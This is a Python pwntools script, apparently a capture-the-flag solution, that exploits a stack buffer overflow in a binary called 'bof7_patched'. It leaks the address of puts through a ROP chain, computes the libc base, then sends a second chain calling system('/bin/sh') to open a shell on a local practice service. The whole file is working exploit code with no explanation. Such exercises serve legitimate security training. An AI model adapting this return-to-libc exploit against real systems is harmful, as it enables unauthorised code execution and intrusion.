from pwn import *

exe = context.binary = ELF('./bof7_patched', checksec=False)
libc = ELF('./libc6-amd64_2.31-0ubuntu9.1_i386.so', checksec=False)
#p = process(exe.path) 
context.log_level = 'debug'

def conn():
    if args.REMOTE:
        return remote('127.0.0.1', 9993)
    else:
        return process(context.binary.path)

p = conn()

pop_rdi = 0x0000000000401263

payload = b'A'*88 
payload += p64(pop_rdi) + p64(exe.got['puts']) 
payload += p64(exe.plt['puts']) 
payload += p64(exe.sym['main'])
p.sendafter(b'something: \n', payload)
libc_leak = u64(p.recv(6) + b'\0\0')
libc.address = libc_leak - libc.sym['puts']

print("Libc leak: " + hex(libc_leak))
print("Libc base: " + hex(libc.address))
print("bin_shell: " + hex(next(libc.search(b'/bin/sh'))))
# input() 
#Payload
payload = b'a'*88 + p64(pop_rdi) + p64(next(libc.search(b'/bin/sh'))) + p64(libc.sym.system)
p.sendafter(b'something: \n', payload)
p.interactive()